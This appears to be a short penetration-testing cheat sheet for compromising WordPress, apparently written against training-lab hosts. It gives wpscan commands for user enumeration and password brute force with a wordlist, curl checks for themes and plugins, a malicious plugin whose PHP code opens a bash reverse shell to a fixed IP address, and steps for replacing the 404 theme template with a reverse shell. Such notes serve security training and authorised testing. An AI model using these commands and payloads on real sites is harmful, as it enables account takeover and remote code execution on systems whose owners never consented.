### Urls
https://inlanefreight.local/wp-sitemap.xml  
/wp-admin  
/wp-content  
/wp-content/plugins  
/wp-content/themes  
### Enum
```
sudo wpscan --url url
sudo wpscan --url url --usernames admin --passwords rockyou.txt
--disable-tls-checks
--force
```
enum users
```
sudo wpscan --url https://ip/ --enumerate u
```
manual enum
```
curl -s http://blog.inlanefreight.local | grep WordPress
curl -s http://blog.inlanefreight.local/ | grep themes
curl -s http://blog.inlanefreight.local/ | grep plugins
curl -s http://blog.inlanefreight.local/?p=1 | grep plugins
```

### Upload Plugin to RCE
```
<?php
/**
* Author: Saeed Bala
* Plugin Name: PHP Code Plugin
* Description: Shell Through Plugins
* Version: 1.0
*/
exec("/bin/bash -c 'bash -i >& /dev/tcp/192.168.45.185/443 0>&1'");
?>

zip -r plug.zip index.php
```
### Update Theme File to RCE 
```
1. Location: Backend -> Theme Editor -> Theme Files -> 404 Template
2. Replace with your rev php shell
3.Access the 404 Template
http://192.168.199.55/wp-content/themes/twentynineteen/404.php
```
